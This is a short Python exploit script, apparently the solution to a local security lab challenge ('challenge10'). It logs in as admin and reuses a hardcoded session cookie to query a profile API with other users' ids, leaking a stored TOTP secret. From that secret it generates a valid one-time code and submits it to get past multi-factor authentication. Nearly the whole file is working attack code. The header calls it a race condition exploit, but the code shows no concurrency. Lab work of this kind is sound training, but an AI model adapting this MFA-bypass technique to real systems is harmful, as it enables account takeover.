#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the race condition exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from urllib.request import urlopen, Request
from struct import pack, unpack
from base64 import b32decode
from re import search
from time import time
from json import load
from hmac import new

def totp(secret):
    remainder = len(secret) % 8
    if remainder == 1 or remainder == 3 or remainder == 6:
         return
    secret = b32decode(secret.upper() + "=" * ((8 - len(secret)) % 8))
    time_counter = pack(">Q", int(time() / 30))
    hash_ = new(secret, time_counter, "sha1").digest()
    index = hash_[-1] & 0x0F
    value = unpack(">L", hash_[index : index + 4])[0] & 0x7FFFFFFF
    return str(value)[-6 :].zfill(6)


id = urlopen(Request('http://localhost:8080/challenge10/login', data=b'username=admin&password=new_password')).read()
id = search(rb"<input name='id' type='hidden' value='([0-9a-zA-Z]{32})'>", id).group(1).decode()
print('id', id)
secret = load(urlopen(Request('http://localhost:8080/challenge10/api/profile?id=999', headers={"Cookie": "session=dS0KVuWA7Rk="})))["variables"]['mfa_active_sessions'][0]['totp']
print("secret", secret)
secret = load(urlopen(Request('http://localhost:8080/challenge10/api/profile?id=abc', headers={"Cookie": "session=dS0KVuWA7Rk="})))["variables"]['mfa_active_sessions'][0]['totp']
print("secret", secret)
print(urlopen(Request('http://localhost:8080/challenge10/mfa', data=f'id={id}&totp={totp(secret)}'.encode())).read())
